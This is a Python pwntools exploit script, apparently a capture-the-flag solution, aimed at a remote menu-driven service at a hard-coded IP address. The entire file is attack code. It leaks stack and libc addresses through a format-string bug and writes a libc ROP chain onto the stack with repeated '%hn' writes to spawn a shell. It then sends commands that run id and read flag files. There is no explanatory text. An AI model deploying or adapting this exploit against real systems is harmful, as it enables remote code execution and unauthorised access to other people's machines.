from pwn import *
import threading, time
context.log_level='error'
HOST,PORT='110.42.47.164',28243
SINK=[]; STOP=[False]
def mk():
    io=remote(HOST,PORT,timeout=25)
    SINK.clear(); STOP[0]=False
    def drain():
        while not STOP[0]:
            try:
                d=io.recv(65536,timeout=0.25)
                if d: SINK.append(d)
            except Exception: break
    threading.Thread(target=drain,daemon=True).start(); time.sleep(0.35); return io
buf=lambda: b''.join(SINK)
def sync(w=0.16):
    time.sleep(w); return buf()
def add(io,data,d=0.2):
    io.sendline(b'1'); sync(0.04)
    io.sendline(str(len(data)).encode()); sync(0.04)
    io.send(data); sync(d)
def show(io,idx=0,d=0.32):
    io.sendline(b'3'); sync(0.04)
    io.sendline(str(idx).encode()); sync(d); return buf()
def dele(io):
    io.sendline(b'2'); sync(0.04)
    io.send(p32(0x10)+b'AAAA'+b'0\n'); sync(0.1)

def attempt(k):
    io=mk()
    add(io, b'%p.'*200+b'\x00', 0.4)
    raw=show(io,0,0.6).replace(b'\n',b'')
    while raw.startswith(b'> '): raw=raw[2:]
    vals=[]
    for s in raw.split(b'.'):
        try: vals.append(int(s,16))
        except Exception: vals.append(0)
    dele(io)
    if len(vals)<60 or (vals[12]-0x29d90)&0xfff: 
        STOP[0]=True; io.close(); return None
    rbp=vals[7]; libc=vals[12]-0x29d90; pie=vals[8]-0x16e7
    show_rsp=rbp-0x30; RET=rbp-0x18; base=rbp+8
    cand={}
    for N in range(6,len(vals)+1):
        v=vals[N-1]; off=v-show_rsp
        if off>=0 and off%8==0:
            M=off//8+6
            if 6<=M<=len(vals)+64 and M!=N: cand.setdefault(M,[]).append(N)
    def pick(A):
        for Q in sorted(cand):
            if Q-1>=len(vals): continue
            if (vals[Q-1]>>16)==(A>>16): return Q,cand[Q][0]
        return None
    chain=[libc+0x29139, libc+0x2a3e5, libc+0x1d8678, libc+0x50d70]
    blob=b''.join(p64(x) for x in chain)
    addrs=[base+i for i in range(0,len(blob),2)]+[RET]
    if any(pick(a) is None for a in addrs):
        print("  a%d unpickable (rbp=%#x)"%(k,rbp)); STOP[0]=True; io.close(); return None
    print("  a%d rbp=%#x pie=%#x libc=%#x OK"%(k,rbp,pie,libc))
    def setptr(Q,S,lo):
        v=0x10000 if lo==0 else lo
        add(io,b'%'+str(v).encode()+b'c%'+str(S).encode()+b'$hn\x00'); show(io); dele(io)
    def wr(A,val):
        Q,S=pick(A); setptr(Q,S,A&0xffff)
        v=0x10000 if val==0 else val
        add(io,b'%'+str(v).encode()+b'c%'+str(Q).encode()+b'$hn\x00'); show(io); dele(io)
    for i in range(0,len(blob),2):
        wr(base+i, u16(blob[i:i+2]))
    wr(RET, (pie+0x1656)&0xffff)
    sync(1.2)
    io.sendline(b'echo ===PWN===; id; cat /flag; cat /flag.txt; cat flag 2>/dev/null; exit')
    time.sleep(1.5)
    out=buf()
    STOP[0]=True
    try: io.close()
    except: pass
    return out

for k in range(12):
    try:
        out=attempt(k)
        if out and b'===' in out:
            print("HIT attempt",k); print(out[-800:].decode('utf-8','replace')); break
        elif out: print("  a%d ran, tail=%r"%(k,out[-120:]))
    except Exception as e:
        print("  a%d EXC %r"%(k,e))